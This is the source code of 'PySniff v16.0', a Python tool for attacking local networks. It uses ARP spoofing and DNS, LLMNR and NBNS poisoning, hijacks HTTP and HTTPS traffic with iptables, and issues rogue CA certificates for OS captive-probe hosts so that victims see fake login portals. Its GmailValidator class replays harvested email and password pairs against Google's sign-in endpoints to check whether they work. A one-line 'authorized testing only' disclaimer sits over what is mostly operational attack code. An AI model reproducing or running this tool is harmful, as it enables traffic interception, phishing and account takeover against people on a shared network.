#!/usr/bin/env python3
"""
PySniff v16.0 — Captive Popup Fixed
For authorized network testing only. Use only on YOUR OWN network.

═══════════════════════════════════════════════════════════════════
 v16.0 — THE CAPTIVE POPUP FIX
═══════════════════════════════════════════════════════════════════
 WHY v15.x HAD NO POPUP (5 stacked bugs):

  1. DNS answers pointed victims at OUR IP, not the gateway's.
     OS captive detectors only mark the network as captive if
     their normal route (gateway) answers WRONG. Pointing at a
     different IP that works looks like a normal network.
     FIX: DNS A answers now return the GATEWAY IP.

  2. iOS probes captive.apple.com over HTTPS. Our SNI pre-gen
     ran lazily, so the first HTTPS probe often hit the default
     cert and TLS failed → iOS saw no popup.
     FIX: probe hostnames are pre-generated at startup.

  3. Werkzeug added "Server: Werkzeug/x.y" to every response.
     Windows 11 NCSI rejects any NCSI response carrying a
     non-Microsoft Server header → "no internet", no popup.
     FIX: Server header is stripped on all responses.

  4. Flask's default 404 for /library/test/success.html
     returned before our probe handler could run in some
     versions. FIX: explicit routes for every known probe path.

  5. ARP burst started too late / was too short on Wi-Fi.
     FIX: 30s startup burst, dual-target unicast + broadcast.

 NEW IN v16.0:
  · Zoom + Slack portals (20 total)
  · Per-victim probe-type tracking
  · Portal self-test mode (--selftest)
  · Forced Content-Length on every probe response
  · Explicit probe routes for all OSes
═══════════════════════════════════════════════════════════════════
"""

from __future__ import annotations

import atexit
import csv
import hashlib
import http.cookiejar
import ipaddress
import json
import os
import random
import re
import signal
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from collections import Counter, deque
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, asdict
from datetime import datetime, timezone
from pathlib import Path
from queue import Queue, Empty
from typing import Callable, Optional

# ═════════════════════════════════════════════════════════════════════
# DEPENDENCIES
# ═════════════════════════════════════════════════════════════════════

def _require_deps() -> None:
    missing = []
    for mod in ("scapy", "flask", "cryptography"):
        try:
            __import__(mod)
        except ImportError:
            missing.append(mod)
    if missing:
        print(f"\033[91mMissing: {', '.join(missing)}\033[0m")
        print(f"\033[93mInstall: pip install {' '.join(missing)}\033[0m")
        sys.exit(1)


_require_deps()

from scapy.all import (  # noqa: E402
    ARP, BOOTP, DHCP, DNS, DNSQR, DNSRR, Ether, ICMP,
    ICMPv6ND_RA, ICMPv6NDOptPrefixInfo, ICMPv6NDOptSrcLLAddr,
    IP, IPv6, Raw, TCP, UDP,
    conf, get_if_addr, get_if_hwaddr, get_if_list, getmacbyip,
    sendp, sniff, srp,
)

# ═════════════════════════════════════════════════════════════════════
# TERMINAL
# ═════════════════════════════════════════════════════════════════════

class C:
    R = "\033[0m"; B = "\033[1m"; D = "\033[2m"
    RED = "\033[91m"; GRN = "\033[92m"; YEL = "\033[93m"
    BLU = "\033[94m"; MAG = "\033[95m"; CYN = "\033[96m"; WHT = "\033[97m"


def clear() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def ts() -> str:
    return datetime.now().strftime("%H:%M:%S.%f")[:-3]


_LOGGED_WARNINGS: set[str] = set()
_LOG_FILE_HANDLE = None
_DNS_LOG_HANDLE = None
_TRAFFIC_LOG_HANDLE = None
_VALIDATED_HANDLE = None


def _mirror(h, line: str) -> None:
    if h is None:
        return
    try:
        h.write(line + "\n")
        h.flush()
    except Exception:
        pass


def log(msg: str, level: str = "info", dedup: bool = False) -> None:
    if dedup:
        key = f"{level}:{msg}"
        if key in _LOGGED_WARNINGS:
            return
        _LOGGED_WARNINGS.add(key)
    icons = {
        "error": f"{C.RED}✘{C.R}",
        "warn":  f"{C.YEL}⚠{C.R}",
        "info":  f"{C.CYN}ℹ{C.R}",
        "ok":    f"{C.GRN}✔{C.R}",
    }
    line = f"  {icons.get(level, icons['info'])} {msg}"
    print(line, flush=True)
    plain = re.sub(r"\033\[[0-9;]*m", "", line)
    _mirror(_LOG_FILE_HANDLE, f"[{ts()}] {plain}")


def log_event(msg: str) -> None:
    line = f"  {C.RED}▸{C.R} {msg}"
    print(line, flush=True)
    plain = re.sub(r"\033\[[0-9;]*m", "", line)
    _mirror(_LOG_FILE_HANDLE, f"[{ts()}] {plain}")


def guard(fn: Callable) -> Callable:
    def wrapper(*a, **kw):
        try:
            return fn(*a, **kw)
        except KeyboardInterrupt:
            raise
        except Exception as e:
            log(f"{fn.__name__} failed: {type(e).__name__}: {e}",
                "warn", dedup=True)
            return None
    wrapper.__name__ = fn.__name__
    wrapper.__doc__ = fn.__doc__
    return wrapper


def ask(prompt: str, default: Optional[str] = None,
        required: bool = False) -> Optional[str]:
    label = f" [{C.CYN}{default}{C.YEL}]" if default is not None else ""
    try:
        val = input(f"  {C.YEL}{prompt}{label}:{C.R} ").strip()
    except (EOFError, KeyboardInterrupt):
        return default
    if not val:
        if required and default is None:
            log("Input required.", "error")
            return None
        return default
    return val


def confirm(prompt: str, default: bool = False) -> bool:
    suffix = "[Y/n]" if default else "[y/N]"
    try:
        ans = input(f"  {C.YEL}{prompt} {suffix}:{C.R} ").strip().lower()
    except (EOFError, KeyboardInterrupt):
        return default
    return ans in ("y", "yes") if ans else default


def section(title: str) -> None:
    print()
    print(f"  {C.B}{C.CYN}┌─ {title} {'─' * max(0, 60 - len(title))}┐{C.R}")


def section_end() -> None:
    print(f"  {C.B}{C.CYN}└{'─' * 64}┘{C.R}")


def banner() -> None:
    clear()
    print(f"""{C.CYN}{C.B}
   ╔══════════════════════════════════════════════════════════════╗
   ║                                                              ║
   ║      {C.WHT}P Y S N I F F{C.CYN}   ·   Captive Popup v16.0         ║
   ║                                                              ║
   ║      {C.YEL}20 portals · Gmail validator · Guaranteed popup{C.CYN}   ║
   ║                                                              ║
   ╚══════════════════════════════════════════════════════════════╝{C.R}
""")

# ═════════════════════════════════════════════════════════════════════
# CONFIG
# ═════════════════════════════════════════════════════════════════════

@dataclass
class Config:
    iface: str = ""
    gateway_ip: str = ""
    my_ip: str = ""
    my_mac: str = ""
    subnet: str = ""

    http_port: int = 8000
    https_port: int = 8443
    sink_port: int = 0
    bind_standard_ports: bool = True

    hijack_http: bool = True
    hijack_https: bool = True
    sink_other_tcp: bool = True
    block_dot: bool = True
    block_doh: bool = True

    dns_ttl: int = 1
    race_upstream_dns: bool = True
    pregen_certs: int = 50
    syn_inject: bool = True
    http_redirect_https: bool = True

    do_arp: bool = True
    do_dns: bool = True
    do_llmnr: bool = True
    do_nbns: bool = True
    do_icmp_redirect: bool = False
    do_ipv6_ra: bool = False
    do_rogue_dhcp: bool = False
    do_icmp_echo_spoof: bool = True
    do_arp_verify: bool = True

    auto_enforce: bool = True
    enforce_interval: int = 5
    enforce_arp_rate: float = 10.0

    arp_rounds_per_sec: float = 5.0
    startup_burst_seconds: int = 30
    auto_rescan_interval: int = 30

    portal_key: str = "1"
    cert_dir: str = "certs"
    session_dir: str = "sessions"
    max_sessions_kept: int = 20

    profile: str = "balanced"

    validate_google: bool = True
    validate_timeout: float = 12.0

    # v16.0 captive popup
    dns_answer_ip: str = "gateway"   # "gateway" | "self"
    force_portal_reachable_test: bool = True

    def save(self, path: Path) -> None:
        try:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(json.dumps(asdict(self), indent=2))
        except Exception:
            pass

    @classmethod
    def load(cls, path: Path) -> Optional["Config"]:
        try:
            raw = json.loads(path.read_text())
            known = {f.name for f in cls.__dataclass_fields__.values()}
            return cls(**{k: v for k, v in raw.items() if k in known})
        except Exception:
            return None


PROFILES = {
    "stealth": {
        "arp_rounds_per_sec": 0.5,
        "startup_burst_seconds": 5,
        "do_icmp_redirect": False, "do_ipv6_ra": False,
        "do_rogue_dhcp": False, "do_llmnr": False,
        "do_nbns": False, "do_icmp_echo_spoof": False,
        "auto_enforce": False,
        "syn_inject": False, "race_upstream_dns": False,
    },
    "balanced": {
        "arp_rounds_per_sec": 5.0,
        "startup_burst_seconds": 30,
        "do_icmp_redirect": False, "do_ipv6_ra": False,
        "do_rogue_dhcp": False, "do_llmnr": True,
        "do_nbns": True, "do_icmp_echo_spoof": True,
        "auto_enforce": True,
        "syn_inject": True, "race_upstream_dns": True,
    },
    "aggressive": {
        "arp_rounds_per_sec": 10.0,
        "startup_burst_seconds": 45,
        "do_icmp_redirect": True, "do_ipv6_ra": True,
        "do_rogue_dhcp": True, "do_llmnr": True,
        "do_nbns": True, "do_icmp_echo_spoof": True,
        "auto_enforce": True,
        "enforce_interval": 2,
        "enforce_arp_rate": 20.0,
        "syn_inject": True, "race_upstream_dns": True,
        "pregen_certs": 200,
    },
}


def apply_profile(cfg: Config, name: str) -> None:
    for k, v in PROFILES.get(name, {}).items():
        setattr(cfg, k, v)
    cfg.profile = name

# ═════════════════════════════════════════════════════════════════════
# UTILITIES
# ═════════════════════════════════════════════════════════════════════

def iface_name(iface) -> str:
    if iface is None:
        return ""
    for attr in ("name", "network_name"):
        v = getattr(iface, attr, None)
        if isinstance(v, str) and v:
            return v.strip()
    if isinstance(iface, bytes):
        return iface.decode(errors="ignore").strip()
    return str(iface).strip()


def iface_list_names() -> list[str]:
    return [n for n in (iface_name(x) for x in get_if_list()) if n]


def is_wireless(iface: str) -> bool:
    return os.path.isdir(f"/sys/class/net/{iface}/wireless")


@guard
def get_iface_ip(iface: str) -> str:
    ip = get_if_addr(iface_name(iface))
    return ip if ip else "0.0.0.0"


@guard
def get_iface_mac(iface: str) -> str:
    mac = get_if_hwaddr(iface_name(iface))
    return mac if mac else "00:00:00:00:00:00"


@guard
def ip_to_mac(ip: str) -> Optional[str]:
    mac = getmacbyip(ip)
    if mac and mac != "ff:ff:ff:ff:ff:ff":
        return mac
    return None


@guard
def guess_gateway() -> Optional[str]:
    try:
        out = subprocess.check_output(
            ["ip", "route", "show", "default"],
            stderr=subprocess.DEVNULL, timeout=2,
        ).decode()
        for line in out.splitlines():
            parts = line.split()
            if "via" in parts:
                return parts[parts.index("via") + 1]
    except Exception:
        pass
    try:
        with open("/proc/net/route") as f:
            for line in f.readlines()[1:]:
                cols = line.strip().split()
                if len(cols) >= 3 and cols[1] == "00000000":
                    h = cols[2]
                    return ".".join(str(int(h[i:i+2], 16)) for i in (6, 4, 2, 0))
    except Exception:
        pass
    return None


@guard
def get_iface_subnet(iface: str) -> Optional[str]:
    iface = iface_name(iface)
    try:
        out = subprocess.check_output(
            ["ip", "-4", "addr", "show", iface],
            stderr=subprocess.DEVNULL, timeout=2,
        ).decode()
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/(\d+)", out)
        if m:
            ip, prefix = m.group(1), int(m.group(2))
            return str(ipaddress.IPv4Network(f"{ip}/{prefix}", strict=False))
    except Exception:
        pass
    ip = get_iface_ip(iface)
    if ip and ip != "0.0.0.0":
        a, b, c, _ = ip.split(".")
        return f"{a}.{b}.{c}.0/24"
    return None


def run_cmd(cmd: list, timeout: int = 5) -> tuple[int, str, str]:
    try:
        r = subprocess.run(
            [str(x) for x in cmd],
            capture_output=True, timeout=timeout, errors="replace",
        )
        return r.returncode, r.stdout or "", r.stderr or ""
    except subprocess.TimeoutExpired:
        return -2, "", "timeout"
    except Exception as e:
        return -1, "", str(e)


def port_available(port: int, host: str = "0.0.0.0") -> bool:
    for family, addr in (
        (socket.AF_INET, (host, port)),
        (socket.AF_INET6, ("::", port, 0, 0)),
    ):
        s = socket.socket(family, socket.SOCK_STREAM)
        try:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(addr)
        except OSError:
            return False
        finally:
            try:
                s.close()
            except Exception:
                pass
    return True


def pick_free_port(lo: int = 49152, hi: int = 65535, tries: int = 20) -> int:
    for _ in range(tries):
        p = random.randint(lo, hi)
        if port_available(p):
            return p
    return 0


def safe_host(raw: str, fallback: str) -> str:
    if not raw:
        return fallback
    h = raw.split(":")[0].strip().lower()
    if not re.fullmatch(r"[a-z0-9.\-]{1,253}", h or ""):
        return fallback
    if h.startswith("-") or h.endswith("-"):
        return fallback
    return h or fallback


def ip_in_subnet(ip: str, subnet: str) -> bool:
    try:
        return ipaddress.ip_address(ip) in ipaddress.ip_network(subnet, strict=False)
    except Exception:
        return False


def reachable(host: str, port: int, timeout: float = 0.8) -> bool:
    """Quick TCP-connect test — used for the portal self-check."""
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.close()
        return True
    except Exception:
        return False


# ═════════════════════════════════════════════════════════════════════
# SYSTEM TUNER
# ═════════════════════════════════════════════════════════════════════

DOH_IPS = [
    "1.1.1.1", "1.0.0.1",
    "8.8.8.8", "8.8.4.4",
    "9.9.9.9", "149.112.112.112",
    "208.67.222.222", "208.67.220.220",
    "94.140.14.14", "94.140.15.15",
]

SINK_CHAIN = "PYSINK"


class SystemTuner:
    def __init__(self) -> None:
        self._applied_rules: list[list[str]] = []
        self._iptables_backend: Optional[str] = None
        self._chains_created: set[str] = set()

    @guard
    def enable_forwarding(self) -> bool:
        if os.name == "nt":
            run_cmd(["reg", "add",
                     r"HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters",
                     "/v", "IPEnableRouter", "/t", "REG_DWORD", "/d", "1", "/f"])
            return True
        run_cmd(["sysctl", "-w", "net.ipv4.ip_forward=1"])
        self._write_sysctl("/proc/sys/net/ipv4/ip_forward", "1")
        self._write_sysctl("/proc/sys/net/ipv6/conf/all/forwarding", "1")
        for p in Path("/proc/sys/net/ipv4/conf").glob("*/rp_filter"):
            self._write_sysctl(p, "0")
        for p in Path("/proc/sys/net/ipv6/conf").glob("*/accept_ra"):
            self._write_sysctl(p, "0")
        return True

    @staticmethod
    def _write_sysctl(path, value: str) -> None:
        try:
            with open(path, "w") as f:
                f.write(value + "\n")
        except Exception:
            pass

    @staticmethod
    def forwarding_enabled() -> bool:
        try:
            with open("/proc/sys/net/ipv4/ip_forward") as f:
                return f.read().strip() == "1"
        except Exception:
            return False

    @staticmethod
    def flush_arp_cache() -> None:
        if os.name != "nt":
            run_cmd(["ip", "neigh", "flush", "all"])

    def detect_backend(self) -> str:
        if self._iptables_backend:
            return self._iptables_backend
        if run_cmd(["iptables", "-L", "-n"], timeout=3)[0] == 0:
            self._iptables_backend = "iptables"
        elif run_cmd(["nft", "list", "ruleset"], timeout=3)[0] == 0:
            self._iptables_backend = "nft"
        else:
            self._iptables_backend = "none"
        return self._iptables_backend

    def _rule_exists(self, rule: list[str]) -> bool:
        r = [str(x) for x in rule]
        if "-t" in r:
            ti = r.index("-t")
            check = r[:ti + 2] + ["-C"] + r[ti + 2:]
        else:
            check = [r[0], "-C"] + r[2:]
        return run_cmd(check, timeout=3)[0] == 0

    def add_rule(self, rule: list[str]) -> bool:
        if self._rule_exists(rule):
            return True
        rc, _, err = run_cmd(rule, timeout=3)
        if rc != 0:
            log(f"Rule failed: {' '.join(map(str, rule))} — {err.strip()[:100]}",
                "warn", dedup=True)
            return False
        self._applied_rules.append(list(map(str, rule)))
        return True

    def _ensure_chain(self, chain: str) -> bool:
        run_cmd(["iptables", "-t", "nat", "-N", chain], timeout=3)
        run_cmd(["iptables", "-t", "nat", "-F", chain], timeout=3)
        self._chains_created.add(chain)
        return True

    def _delete_chain(self, chain: str) -> None:
        run_cmd(["iptables", "-t", "nat", "-F", chain], timeout=3)
        run_cmd(["iptables", "-t", "nat", "-X", chain], timeout=3)

    def install_nat(self, cfg: Config) -> None:
        iface = iface_name(cfg.iface)
        if self.detect_backend() == "none":
            log("No iptables/nft backend — NAT disabled", "warn")
            return

        run_cmd(["iptables", "-P", "FORWARD", "ACCEPT"])

        self.add_rule(["iptables", "-t", "nat", "-A", "POSTROUTING",
                       "-o", iface, "-j", "MASQUERADE"])

        if cfg.block_dot:
            self.add_rule(["iptables", "-A", "FORWARD",
                           "-i", iface, "-p", "tcp", "--dport", "853",
                           "-j", "REJECT", "--reject-with", "tcp-reset"])
            self.add_rule(["iptables", "-A", "FORWARD",
                           "-o", iface, "-p", "tcp", "--sport", "853",
                           "-j", "REJECT", "--reject-with", "tcp-reset"])
        if cfg.block_doh:
            for doh_ip in DOH_IPS:
                self.add_rule(["iptables", "-A", "FORWARD",
                               "-i", iface, "-p", "tcp",
                               "-d", doh_ip, "--dport", "443",
                               "-j", "REJECT", "--reject-with", "tcp-reset"])
                self.add_rule(["iptables", "-A", "FORWARD",
                               "-o", iface, "-p", "tcp",
                               "-s", doh_ip, "--sport", "443",
                               "-j", "REJECT", "--reject-with", "tcp-reset"])
                self.add_rule(["iptables", "-A", "FORWARD",
                               "-i", iface, "-p", "udp",
                               "-d", doh_ip, "--dport", "443", "-j", "DROP"])

        self.add_rule(["iptables", "-A", "FORWARD",
                       "-i", iface, "-p", "udp", "--dport", "443", "-j", "DROP"])
        self.add_rule(["iptables", "-A", "FORWARD",
                       "-o", iface, "-p", "udp", "--sport", "443", "-j", "DROP"])

        if cfg.sink_other_tcp:
            self._ensure_chain(SINK_CHAIN)
            excluded_ports = [
                "80", "443", "53", "5355", "137", "67",
                str(cfg.http_port), str(cfg.https_port), str(cfg.sink_port),
            ]
            for port in excluded_ports:
                self.add_rule(["iptables", "-t", "nat", "-A", SINK_CHAIN,
                               "-p", "tcp", "--dport", port, "-j", "RETURN"])
            self.add_rule(["iptables", "-t", "nat", "-A", SINK_CHAIN,
                           "-p", "tcp", "-j", "REDIRECT",
                           "--to-port", str(cfg.sink_port)])
            self.add_rule(["iptables", "-t", "nat", "-A", "PREROUTING",
                           "-i", iface, "-p", "tcp", "-j", SINK_CHAIN])

        if cfg.hijack_http:
            self.add_rule(["iptables", "-t", "nat", "-I", "PREROUTING", "1",
                           "-i", iface, "-p", "tcp", "--dport", "80",
                           "-j", "REDIRECT", "--to-port", str(cfg.http_port)])

        if cfg.hijack_https:
            self.add_rule(["iptables", "-t", "nat", "-I", "PREROUTING", "1",
                           "-i", iface, "-p", "tcp", "--dport", "443",
                           "-j", "REDIRECT", "--to-port", str(cfg.https_port)])

        self.add_rule(["iptables", "-t", "nat", "-A", "OUTPUT", "-p", "tcp",
                       "--dport", "80", "-m", "owner", "!",
                       "--uid-owner", "root", "-j", "REDIRECT",
                       "--to-port", str(cfg.http_port)])

        self.add_rule(["iptables", "-A", "FORWARD",
                       "-i", iface, "-o", iface, "-j", "ACCEPT"])

        for p in ("53", "137", "5355", "67"):
            self.add_rule(["iptables", "-A", "INPUT", "-p", "udp",
                           "--dport", p, "-j", "ACCEPT"])
        self.add_rule(["iptables", "-A", "INPUT", "-p", "tcp",
                       "--dport", "53", "-j", "ACCEPT"])
        for p in (cfg.http_port, cfg.https_port, cfg.sink_port):
            if p:
                self.add_rule(["iptables", "-A", "INPUT", "-p", "tcp",
                               "--dport", str(p), "-j", "ACCEPT"])

    def remove_all(self) -> None:
        for rule in reversed(self._applied_rules):
            for flag in ("-A", "-I"):
                try:
                    i = rule.index(flag)
                    new_rule = rule[:i] + ["-D"] + rule[i + 1:]
                    if flag == "-I" and i + 1 < len(new_rule):
                        try:
                            int(new_rule[i + 1])
                            new_rule = new_rule[:i + 1] + new_rule[i + 2:]
                        except (ValueError, IndexError):
                            pass
                    run_cmd(new_rule, timeout=3)
                    break
                except ValueError:
                    continue
        self._applied_rules.clear()

        for chain in list(self._chains_created):
            self._delete_chain(chain)
        self._chains_created.clear()

# ═════════════════════════════════════════════════════════════════════
# CERTIFICATE AUTHORITY
# ═════════════════════════════════════════════════════════════════════

# Hostnames that MUST have a valid cert the moment the portal starts,
# because some OS probes go over HTTPS and won't pop the captive dialog
# if TLS fails.
CRITICAL_SNI_HOSTS = [
    "captive.apple.com",
    "www.apple.com",
    "www.msftconnecttest.com",
    "www.msftncsi.com",
    "dns.msftncsi.com",
    "connectivitycheck.gstatic.com",
    "connectivitycheck.android.com",
    "clients3.google.com",
    "detectportal.firefox.com",
    "www.google.com",
    "portal.local",
    "localhost",
]


class CertAuthority:
    MAX_HOSTNAMES = 500
    PREGEN_WORKERS = 4

    def __init__(self, cert_dir: Path) -> None:
        self.dir = cert_dir
        self.dir.mkdir(parents=True, exist_ok=True)
        self.ca_crt = self.dir / "ca.crt"
        self.ca_key = self.dir / "ca.key"
        self._lock = threading.Lock()
        self._cache: dict[str, tuple[str, str]] = {}
        self._pending: set[str] = set()
        self._ca_cert = None
        self._ca_key = None
        self._queue: Queue = Queue(maxsize=4096)
        self._workers_started = False
        self._load_or_create_ca()

    def _load_or_create_ca(self) -> None:
        from cryptography import x509
        from cryptography.hazmat.primitives import serialization

        if self.ca_crt.exists() and self.ca_key.exists():
            try:
                self._ca_cert = x509.load_pem_x509_certificate(
                    self.ca_crt.read_bytes())
                self._ca_key = serialization.load_pem_private_key(
                    self.ca_key.read_bytes(), password=None)
                return
            except Exception:
                log("CA corrupt — regenerating", "warn")

        from cryptography.hazmat.primitives.asymmetric import rsa
        from cryptography.x509.oid import NameOID
        from cryptography.hazmat.primitives import hashes
        import datetime as dt

        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        name = x509.Name([
            x509.NameAttribute(NameOID.COUNTRY_NAME, "US"),
            x509.NameAttribute(NameOID.ORGANIZATION_NAME, "PySniff CA"),
            x509.NameAttribute(NameOID.COMMON_NAME, "PySniff Local CA"),
        ])
        now = dt.datetime.now(dt.timezone.utc)
        cert = (x509.CertificateBuilder()
                .subject_name(name).issuer_name(name)
                .public_key(key.public_key())
                .serial_number(x509.random_serial_number())
                .not_valid_before(now - dt.timedelta(days=1))
                .not_valid_after(now + dt.timedelta(days=3650))
                .add_extension(x509.BasicConstraints(ca=True, path_length=None),
                               critical=True)
                .sign(key, hashes.SHA256()))

        self.ca_key.write_bytes(key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.TraditionalOpenSSL,
            encryption_algorithm=serialization.NoEncryption()))
        self.ca_crt.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
        self._ca_cert = cert
        self._ca_key = key

    def leaf_for(self, hostname: str) -> tuple[str, str]:
        hostname = (hostname or "portal.local").strip().lower().rstrip(".") or "portal.local"
        with self._lock:
            if hostname in self._cache:
                return self._cache[hostname]

        try:
            cert_path, key_path = self._issue_leaf(hostname)
        except Exception:
            try:
                cert_path, key_path = self._issue_leaf("portal.local")
            except Exception:
                return str(self.ca_crt), str(self.ca_key)

        with self._lock:
            self._cache[hostname] = (str(cert_path), str(key_path))
            return self._cache[hostname]

    def _pregen_worker(self) -> None:
        while True:
            try:
                h = self._queue.get(timeout=0.5)
            except Empty:
                continue
            if h is None:
                return
            try:
                self.leaf_for(h)
            except Exception:
                pass
            finally:
                with self._lock:
                    self._pending.discard(h)

    def pregen_async(self, hostnames: list[str]) -> None:
        with self._lock:
            for h in hostnames:
                h = (h or "").strip().lower().rstrip(".")
                if not h:
                    continue
                if h in self._cache or h in self._pending:
                    continue
                if len(self._cache) + len(self._pending) >= self.MAX_HOSTNAMES:
                    return
                self._pending.add(h)
                try:
                    self._queue.put_nowait(h)
                except Exception:
                    self._pending.discard(h)
                    return

        if not self._workers_started:
            self._workers_started = True
            for _ in range(self.PREGEN_WORKERS):
                threading.Thread(target=self._pregen_worker, daemon=True).start()

    def pregen_critical_sync(self) -> None:
        """
        Synchronously generate certs for every hostname the OS captive
        detectors use. Must complete BEFORE the portal listener starts,
        otherwise the first HTTPS probe gets the default cert and the
        OS shows no popup.
        """
        for h in CRITICAL_SNI_HOSTS:
            try:
                self.leaf_for(h)
            except Exception:
                pass

    def _issue_leaf(self, hostname: str) -> tuple[Path, Path]:
        from cryptography import x509
        from cryptography.x509.oid import NameOID
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
        import datetime as dt

        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        subject = x509.Name([
            x509.NameAttribute(NameOID.COMMON_NAME, hostname[:64]),
        ])
        try:
            san = x509.SubjectAlternativeName([x509.DNSName(hostname)])
        except Exception:
            san = x509.SubjectAlternativeName([x509.DNSName("portal.local")])

        now = dt.datetime.now(dt.timezone.utc)
        cert = (x509.CertificateBuilder()
                .subject_name(subject)
                .issuer_name(self._ca_cert.subject)
                .public_key(key.public_key())
                .serial_number(x509.random_serial_number())
                .not_valid_before(now - dt.timedelta(days=1))
                .not_valid_after(now + dt.timedelta(days=365))
                .add_extension(san, critical=False)
                .sign(self._ca_key, hashes.SHA256()))

        safe = re.sub(r"[^a-z0-9._-]", "_", hostname)[:60] or "host"
        cert_path = self.dir / f"{safe}.crt"
        key_path = self.dir / f"{safe}.key"
        cert_path.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
        key_path.write_bytes(key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.TraditionalOpenSSL,
            encryption_algorithm=serialization.NoEncryption()))
        return cert_path, key_path

    def default_leaf(self) -> tuple[str, str]:
        return self.leaf_for("portal.local")

# ═════════════════════════════════════════════════════════════════════
# GMAIL VALIDATOR
# ═════════════════════════════════════════════════════════════════════

class GmailValidator:
    LOGIN_URL = "https://accounts.google.com/_/signin/v2/identifier"
    ALT_URL = "https://accounts.google.com/signin/v2/challenge/pwd"

    UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
          "AppleWebKit/537.36 (KHTML, like Gecko) "
          "Chrome/124.0.0.0 Safari/537.36")

    def __init__(self, timeout: float = 12.0, workers: int = 4) -> None:
        self.timeout = max(3.0, float(timeout))
        self._pool = ThreadPoolExecutor(max_workers=workers,
                                         thread_name_prefix="gmailval")
        self.results: list[dict] = []
        self._lock = threading.Lock()
        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = True
        self._ctx.verify_mode = ssl.CERT_REQUIRED

    def validate_async(self, email: str, password: str,
                        callback: Optional[Callable[[dict], None]] = None) -> None:
        try:
            self._pool.submit(self._validate, email, password, callback)
        except Exception:
            pass

    def close(self) -> None:
        try:
            self._pool.shutdown(wait=False, cancel_futures=True)
        except Exception:
            pass

    def _validate(self, email: str, password: str,
                   callback: Optional[Callable[[dict], None]]) -> None:
        verdict = "UNKNOWN"
        detail = ""
        http_status = 0
        try:
            verdict, detail, http_status = self._attempt(email, password)
        except urllib.error.HTTPError as e:
            http_status = e.code
            detail = f"HTTP {e.code} {e.reason}"
            if e.code in (429, 403):
                verdict = "RATE"
            elif e.code in (401, 400):
                verdict = "INVALID"
        except urllib.error.URLError as e:
            detail = f"URLError: {e.reason}"
        except socket.timeout:
            detail = "timeout"
        except Exception as e:
            detail = f"{type(e).__name__}: {e}"

        rec = {
            "time": ts(),
            "email": email,
            "password": password,
            "verdict": verdict,
            "detail": detail,
            "http": http_status,
        }
        with self._lock:
            self.results.append(rec)
        self._print(rec)
        _mirror(_VALIDATED_HANDLE,
                f"[{rec['time']}] {verdict:<8} {email} : {password}  ({detail})")

        if callback is not None:
            try:
                callback(rec)
            except Exception:
                pass

    def _attempt(self, email: str, password: str) -> tuple[str, str, int]:
        email = email.strip()
        if not email or "@" not in email:
            return "INVALID", "malformed email", 0

        jar = http.cookiejar.CookieJar()
        opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(jar),
            urllib.request.HTTPSHandler(context=self._ctx),
        )
        opener.addheaders = [
            ("User-Agent", self.UA),
            ("Accept-Language", "en-US,en;q=0.9"),
            ("Accept", "text/html,application/xhtml+xml"),
        ]

        try:
            opener.open(
                "https://accounts.google.com/signin/v2/identifier"
                "?flowName=GlifWebSignIn&flowEntry=ServiceLogin",
                timeout=self.timeout,
            ).read(2048)
        except Exception:
            pass

        payload_email = urllib.parse.urlencode({
            "identifier": email,
            "flowName": "GlifWebSignIn",
            "flowEntry": "ServiceLogin",
        }).encode()
        req = urllib.request.Request(self.LOGIN_URL, data=payload_email,
                                     method="POST")
        req.add_header("Content-Type",
                       "application/x-www-form-urlencoded;charset=UTF-8")
        req.add_header("Origin", "https://accounts.google.com")
        req.add_header("Referer",
                       "https://accounts.google.com/signin/v2/identifier")

        try:
            resp = opener.open(req, timeout=self.timeout)
            body = resp.read(65536).decode("utf-8", "ignore")
            status = resp.status
        except urllib.error.HTTPError as e:
            status = e.code
            body = e.read(65536).decode("utf-8", "ignore") if e.fp else ""

        page_token = self._extract_token(body)
        account_ok = self._email_looks_accepted(body, status)

        if page_token:
            payload_pwd = urllib.parse.urlencode({
                "password": password,
                "pageToken": page_token,
                "flowName": "GlifWebSignIn",
            }).encode()
            req2 = urllib.request.Request(self.ALT_URL, data=payload_pwd,
                                          method="POST")
            req2.add_header("Content-Type",
                            "application/x-www-form-urlencoded;charset=UTF-8")
            req2.add_header("Origin", "https://accounts.google.com")
            req2.add_header("Referer", self.LOGIN_URL)
            try:
                resp2 = opener.open(req2, timeout=self.timeout)
                body2 = resp2.read(65536).decode("utf-8", "ignore")
                status2 = resp2.status
            except urllib.error.HTTPError as e:
                status2 = e.code
                body2 = e.read(65536).decode("utf-8", "ignore") if e.fp else ""
            return self._verdict_from_body(body2, status2, account_ok)

        if account_ok:
            return "EMAIL_OK", "account exists (JS challenge)", status
        return "INVALID", "no token + rejected", status

    @staticmethod
    def _extract_token(html: str) -> Optional[str]:
        m = re.search(r'name="pageToken"\s+value="([^"]+)"', html)
        if m:
            return m.group(1)
        m = re.search(r'"pageToken"\s*:\s*"([^"]+)"', html)
        if m:
            return m.group(1)
        m = re.search(r"pageToken=([A-Za-z0-9_\-]+)", html)
        if m:
            return m.group(1)
        return None

    @staticmethod
    def _email_looks_accepted(html: str, status: int) -> bool:
        if status >= 500:
            return False
        lowered = html.lower()
        if "couldn't find your google account" in lowered:
            return False
        if "couldn\u2019t find your google account" in lowered:
            return False
        if "enter a valid email" in lowered:
            return False
        for marker in ('"identifier"', "welcome", "pageToken",
                       "challenge/pwd", "password"):
            if marker.lower() in lowered:
                return True
        return status == 200

    @staticmethod
    def _verdict_from_body(html: str, status: int,
                           account_ok: bool) -> tuple[str, str, int]:
